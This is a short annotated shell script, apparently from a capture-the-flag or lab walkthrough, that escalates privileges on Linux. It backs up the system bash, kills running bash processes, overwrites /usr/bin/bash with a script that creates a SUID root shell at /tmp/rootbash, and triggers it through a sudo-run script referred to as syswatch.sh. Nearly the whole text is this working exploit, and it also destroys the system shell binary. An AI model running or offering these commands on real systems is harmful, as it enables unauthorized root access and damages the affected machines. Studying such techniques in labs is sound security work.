# 1. Backup real bash
# What it does: backup the original bash binary to a safe location.
# Why here: preserve a functional shell for use in the hijack script shebang and for later restoration.
cp /usr/bin/bash /tmp/bash.bak

# 2. Switch to sh, kill bash processes
exec sh
pkill -9 bash
lsof /usr/bin/bash

# 3. Overwrite with malicious script
# What it does: replace the real bash with a malicious SUID-creating script.
# Why here: leverage the sudo-run syswatch.sh to execute this script as root.
cat > /usr/bin/bash << 'EOF'
#!/tmp/bash.bak
# What it does: copy the backed-up bash to a persistent SUID location.
# Why here: create a root-owned SUID shell when the hijack script is executed via sudo.
cp /tmp/bash.bak /tmp/rootbash
# What it does: set the SUID bit on the newly created rootbash.
# Why here: finalize the creation of the privilege escalation primitive.
chmod 4755 /tmp/rootbash
EOF

# 4. Trigger via sudo
sudo /path/to/vulnerable_script.sh
